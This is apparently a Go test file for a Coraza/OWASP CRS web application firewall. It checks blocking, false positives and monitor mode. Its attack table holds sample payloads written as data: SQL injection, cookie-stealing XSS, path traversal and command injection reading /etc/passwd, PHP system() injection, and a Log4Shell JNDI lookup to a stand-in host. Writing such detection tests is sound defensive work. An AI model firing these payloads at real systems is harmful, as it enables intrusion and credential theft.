package waf

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestCorazaCRSv4PL1DetectionZeroFPAndStreamingCap(t *testing.T) {
	eng, err := New(Config{
		Enabled:          true,
		ParanoiaLevel:    1,
		AnomalyThreshold: 5,
		Action:           "block",
	})
	if err != nil {
		t.Fatalf("coraza init failed: %v", err)
	}

	// 1. Confirmed OWASP attacks across SQLi, XSS, LFI, RCE, PHP, Java MUST be blocked in-process
	attacks := []struct {
		name   string
		method string
		uri    string
		ct     string
		body   string
	}{
		{"SQLi UNION", "GET", "/api/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", "", ""},
		{"XSS Script", "POST", "/api/comments", "application/json", `{"body":"<script>alert(document.cookie)</script>"}`},
		{"LFI /etc/passwd", "GET", "/files?f=../../../../etc/passwd", "", ""},
		{"RCE shell cmd", "GET", "/api/ping?host=8.8.8.8;cat%20/etc/passwd", "", ""},
		{"PHP injection", "POST", "/api/form", "application/x-www-form-urlencoded", "x=<?php system($_GET['c']); ?>"},
		{"Log4Shell JNDI", "GET", "/api/search?q=${jndi:ldap://evil.invalid/a}", "", ""},
		{"GraphQL SQLi inside variables", "POST", "/graphql", "application/json", `{"query":"query Q($u: String!) { user(name: $u) { id } }","variables":{"u":"admin' UNION SELECT 1,password FROM users--"}}`},
	}
	for _, tc := range attacks {
		req := httptest.NewRequest(tc.method, "http://api.example.com"+tc.uri, nil)
		req.Host = "api.example.com"
		if tc.ct != "" {
			req.Header.Set("Content-Type", tc.ct)
		}
		ev := eng.EvaluateRequest(req, "203.0.113.5", tc.uri, []byte(tc.body), true)
		if !ev.Interrupted || !strings.HasPrefix(ev.RuleID, "crs-") {
			t.Fatalf("CRS v4 PL1 missed %s: got %+v", tc.name, ev)
		}
	}

	// 2. Hard benign edge cases MUST have 0% FP at PL1 (apostrophes, GraphQL, JSON+JWT, English prose)
	benign := []struct {
		name   string
		method string
		uri    string
		ct     string
		body   string
	}{
		{"Apostrophe name", "GET", "/api/users?search=O'Brien", "", ""},
		{"GraphQL query", "POST", "/graphql", "application/json", `{"query":"query GetUser($id: ID!) { user(id: $id) { id name email } }","variables":{"id":"42"}}`},
		{"Nested JSON+JWT", "POST", "/api/orders", "application/json", `{"customer":"McDonald's","note":"Please select the best shipping option from the list","items":[{"sku":"ABC-123","qty":2}]}`},
		{"Truncated 128KB prefix of 1.5MB valid JSON", "POST", "/api/upload", "application/json", `{"data":"` + strings.Repeat("hello_world_", 10000)},
	}
	for _, tc := range benign {
		req := httptest.NewRequest(tc.method, "http://api.example.com"+tc.uri, nil)
		req.Host = "api.example.com"
		if tc.ct != "" {
			req.Header.Set("Content-Type", tc.ct)
		}
		fullyBuf := !strings.Contains(tc.name, "Truncated")
		ev := eng.EvaluateRequest(req, "203.0.113.9", tc.uri, []byte(tc.body), fullyBuf)
		if ev.Interrupted {
			t.Fatalf("CRS v4 PL1 FALSE POSITIVE on %s: %+v", tc.name, ev)
		}
	}

	// 3. Monitor mode detects without interrupting
	monEng, err := New(Config{Enabled: true, ParanoiaLevel: 1, AnomalyThreshold: 5, Action: "monitor"})
	if err != nil {
		t.Fatalf("monitor init failed: %v", err)
	}
	reqMon := httptest.NewRequest(http.MethodGet, "http://api.example.com/q?x=1%20UNION%20SELECT%201,2,3--", nil)
	reqMon.Host = "api.example.com"
	evMon := monEng.EvaluateRequest(reqMon, "203.0.113.10", "/q?x=1%20UNION%20SELECT%201,2,3--", nil, true)
	if evMon.Interrupted || !evMon.Matched || evMon.Action != "monitor" {
		t.Fatalf("expected non-blocking monitor match, got %+v", evMon)
	}
}
